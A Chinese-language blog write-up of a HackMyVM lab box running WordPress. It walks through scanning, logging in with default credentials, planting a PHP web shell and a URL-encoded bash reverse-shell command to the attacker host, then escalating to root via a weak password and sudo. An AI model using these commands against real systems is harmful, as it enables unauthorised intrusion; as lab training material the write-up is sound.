+++
date = '2026-12-18T16:36:50+08:00'
draft = false
title = '[HMV]Chinese2渗透记录'
tags = ['渗透','HackMyVM','WordPress']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.37

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.37     00:0c:29:ac:76:07       VMware, Inc.
10.10.10.254    00:50:56:ed:44:c5       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.976 seconds (129.55 hosts/sec). 4 responded
```

探测开放端口, 只有一个web服务

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.37   
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 16:39 +0800
Nmap scan report for 10.10.10.37
Host is up (0.00019s latency).
Not shown: 65534 closed tcp ports (conn-refused)
PORT   STATE SERVICE
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.82 seconds
```

详细扫描, 发现该端口运行的是一个wordpress站点

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ nmap -sT -sV -sC -O -p80,1 10.10.10.37
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 16:40 +0800
Nmap scan report for 10.10.10.37
Host is up (0.00037s latency).

PORT   STATE  SERVICE VERSION
1/tcp  closed tcpmux
80/tcp open   http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
| http-robots.txt: 1 disallowed entry
|_/wp-admin/
|_http-generator: WordPress 4.9.18
|_http-title: Chinese2 &#8211; Just another WordPress site
MAC Address: 00:0C:29:AC:76:07 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/18%OT=80%CT=1%CU=36073%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B24F188%P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=10C%TI=Z%CI=I%TS
OS:=8)SEQ(SP=102%GCD=1%ISR=10B%TI=Z%CI=I%TS=8)SEQ(SP=106%GCD=1%ISR=106%TI=Z
OS:%CI=I%TS=8)SEQ(SP=108%GCD=1%ISR=10B%TI=Z%CI=I%TS=8)SEQ(SP=109%GCD=1%ISR=
OS:109%TI=Z%CI=I%II=I%TS=8)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW
OS:7%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=7120%W2=7120%W3=7120%
OS:W4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M5B4NNSNW7%CC=Y%Q=)T1
OS:(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%
OS:S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B
OS:1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=
OS:Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0
OS:%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.19 seconds
```

漏洞扫描, 发现一个用户`123456`

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ nmap -Pn --script=vuln -p80 10.10.10.37
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 16:41 +0800
Nmap scan report for 10.10.10.37
Host is up (0.00037s latency).

PORT   STATE SERVICE
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-wordpress-users:
| Username found: 123456
|_Search stopped at ID #25. Increase the upper limit if necessary with 'http-wordpress-users.limit'
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.37
|   Found the following possible CSRF vulnerabilities:                                       
|                                             
|     Path: http://10.10.10.37:80/            
|     Form id: search-form-6b24f1d966556      
|_    Form action: http://chinese2/           
| http-enum:                                  
|   /wp-login.php: Possible admin folder      
|   /wp-json: Possible admin folder           
|   /robots.txt: Robots file                  
|   /readme.html: Wordpress version: 2        
|   /: WordPress version: 4.9.18              
|   /feed/: Wordpress version: 4.9.18         
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.                                
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.                          
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.                              
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.                           
|   /wp-login.php: Wordpress login page.      
|   /wp-admin/upgrade.php: Wordpress login page.                                             
|   /readme.html: Interesting, a readme.      
|_  /0/: Potentially interesting folder       
MAC Address: 00:0C:29:AC:76:07 (VMware)       

Nmap done: 1 IP address (1 host up) scanned in 389.09 seconds
```

## WordPress渗透

访问wordpress, 提示我们上传php

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/chinese2/wordpress%E6%8F%90%E7%A4%BA.jpg)

访问/wp-admin, 尝试用户名和密码都是`123456`, 直接登录成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/chinese2/%E7%99%BB%E5%BD%95%E6%88%90%E5%8A%9F.jpg)

在Appearance-Editor中向404Template插入恶意代码

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/chinese2/%E6%8F%92%E5%85%A5%E6%81%B6%E6%84%8F%E4%BB%A3%E7%A0%81.jpg)

攻击机开启监听, 靶机访问一个不存在的页面, 发现虽然能反弹shell但会立刻断开

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.37] 32866
bash: cannot set terminal process group (1171): Inappropriate ioctl for device
bash: no job control in this shell
www-data@chinese2:/var/www/html$ exit

```

尝试从media上传

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/chinese2/%E4%BB%8EMedia%E4%B8%8A%E4%BC%A0.avif)

点击右侧的Edit, 根据引导即可来到php上传的位置

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/chinese2/RCE.avif)

访问`http://chinese2/wp-content/uploads/2026/12/shell.php?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F10.10.10.3%2F4444+0%3E%261%22`, 这次能拿到shell了

```shell
┌──(kali㉿kali)-[~/chinese2]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.37] 32904
bash: cannot set terminal process group (1171): Inappropriate ioctl for device
bash: no job control in this shell
www-data@chinese2:/var/www/html/wp-content/uploads/2026/12$
```

## 权限提升

在网站根目录中发现user.txt

```shell
www-data@chinese2:/var/www/html$ ls -lah
total 212K
drwxr-xr-x  5 www-data www-data 4.0K Nov 15 18:42 .
drwxr-xr-x  3 root     root     4.0K Nov 14 18:30 ..
-rwxr-xr-x  1 www-data www-data  235 Nov 14 18:49 .htaccess
-rwxr-xr-x  1 www-data www-data  418 Sep 25  2013 index.php
-rwxr-xr-x  1 www-data www-data  20K Jan  6  2018 license.txt
-rwxr-xr-x  1 www-data www-data 7.3K Mar 18  2018 readme.html
-rw-r--r--  1 www-data www-data  141 Nov 15 18:42 user.txt
-rwxr-xr-x  1 www-data www-data 6.8K Dec 13  2018 wp-activate.php
drwxr-xr-x  9 www-data www-data 4.0K May 13  2021 wp-admin
-rwxr-xr-x  1 www-data www-data  364 Dec 19  2015 wp-blog-header.php
-rwxr-xr-x  1 www-data www-data 1.9K May  2  2018 wp-comments-post.php
-rwxr-xr-x  1 www-data www-data 2.8K Dec 16  2015 wp-config-sample.php
-rwxr-xr-x  1 root     root     2.8K Nov 21 23:02 wp-config.php
drwxr-xr-x  6 www-data www-data 4.0K Dec 18 17:01 wp-content
-rwxr-xr-x  1 www-data www-data 3.6K Aug 20  2017 wp-cron.php
drwxr-xr-x 18 www-data www-data  12K May 13  2021 wp-includes
-rwxr-xr-x  1 www-data www-data 2.4K Nov 21  2016 wp-links-opml.php
-rwxr-xr-x  1 www-data www-data 3.3K Aug 22  2017 wp-load.php
-rwxr-xr-x  1 www-data www-data  37K Dec 13  2018 wp-login.php
-rwxr-xr-x  1 www-data www-data 7.9K Jan 11  2017 wp-mail.php
-rwxr-xr-x  1 www-data www-data  16K Oct  4  2017 wp-settings.php
-rwxr-xr-x  1 www-data www-data  30K Apr 29  2018 wp-signup.php
-rwxr-xr-x  1 www-data www-data 4.6K Oct 23  2017 wp-trackback.php
-rwxr-xr-x  1 www-data www-data 3.0K Aug 31  2016 xmlrpc.php
www-data@chinese2:/var/www/html$ cat user.txt
flag{Great job, you've reached the user stage! Now escalate to root.}
Hint: The key is the first lowercase letter, both for name and secret.
```

*提示:无论是用户名还是密码, 第一个小写字母是关键(a?)*

来到家目录, 发现有一个名为`a`的家目录

```shell
www-data@chinese2:/var/www/html$ cd /home; ls -lah
cd /home; ls -lah
total 12K
drwxr-xr-x  3 root root 4.0K Oct 31 08:00 .
drwxr-xr-x 23 root root 4.0K Nov 21 23:35 ..
drwxr-xr-x 18 a    a    4.0K Nov 21 23:35 a
www-data@chinese2:/home$ cd a;ls -lah
cd a;ls -lah
total 21M
drwxr-xr-x 18 a    a    4.0K Nov 21 23:35 .
drwxr-xr-x  3 root root 4.0K Oct 31 08:00 ..
-rw-------  1 a    a    5.4K Nov 21 22:51 .ICEauthority
-rw-------  1 a    a     115 Nov 21 23:35 .Xauthority
-rw-------  1 a    a     160 Nov 21 23:35 .bash_history
-rw-r--r--  1 a    a     220 Oct 31 08:00 .bash_logout
-rw-r--r--  1 a    a    3.6K Oct 31 08:00 .bashrc
drwx------ 16 a    a    4.0K Nov 14 20:10 .cache
drwx------  3 a    a    4.0K Oct 31 08:34 .compiz
drwx------ 16 a    a    4.0K Oct 31 08:35 .config
drwx------  3 a    a    4.0K Nov 15 18:47 .dbus
-rw-r--r--  1 a    a      26 Oct 31 08:35 .dmrc
drwx------  3 a    a    4.0K Nov 21 22:51 .gconf
drwxr-xr-x 24 a    a    4.0K Nov 14 20:11 .gimp-2.8
drwx------  3 a    a    4.0K Oct 31 08:01 .local
-rw-r--r--  1 a    a     675 Oct 31 08:00 .profile
drwxrwxr-x  3 a    a    4.0K Oct 31 08:42 .thumbnails
-rw-------  1 a    a     314 Nov 21 23:35 .xsession-errors
-rw-------  1 a    a     314 Nov 15 18:55 .xsession-errors.old
-rw-------  1 a    a     21M Oct 31 08:41 core
-rw-r--r--  1 a    a    8.8K Oct 31 08:00 examples.desktop
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 下载
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 公共的
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 图片
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 文档
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 桌面
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 模板
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 视频
drwxr-xr-x  2 a    a    4.0K Oct 31 08:01 音乐
```

终端升级

```shell
www-data@chinese2:/etc/cron.d$ python -c "import pty;pty.spawn('/bin/bash')"
```

尝试使用`a`作为密码切换到`a`用户

```shell
www-data@chinese2:/etc/cron.d$ su a
Password: a

a@chinese2:/etc/cron.d$
```

sudo -l, 发现能执行任何命令

```shell
a@chinese2:/etc/cron.d$ sudo -l
sudo -l
[sudo] password for a: a

匹配 %2$s 上 %1$s 的默认条目：
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

用户 a 可以在 chinese2 上运行以下命令：
    (ALL : ALL) ALL
```

直接提权读flag

```shell
a@chinese2:/etc/cron.d$ sudo su
root@chinese2:/etc/cron.d# cd /root;ls -la
总用量 24
drwx------  2 root root 4096 11月 21 23:33 .
drwxr-xr-x 23 root root 4096 11月 21 23:35 ..
-rw-r--r--  1 root root 3106  2月 20  2014 .bashrc
-rw-------  1 root root  515 11月 21 23:04 .mysql_history
-rw-r--r--  1 root root  140  2月 20  2014 .profile
-rw-r--r--  1 root root   49 11月 14 19:27 root.txt
root@chinese2:~# cat root.txt
flag{Congratulations, you have rooted this box!}
```

很简单的一台靶机
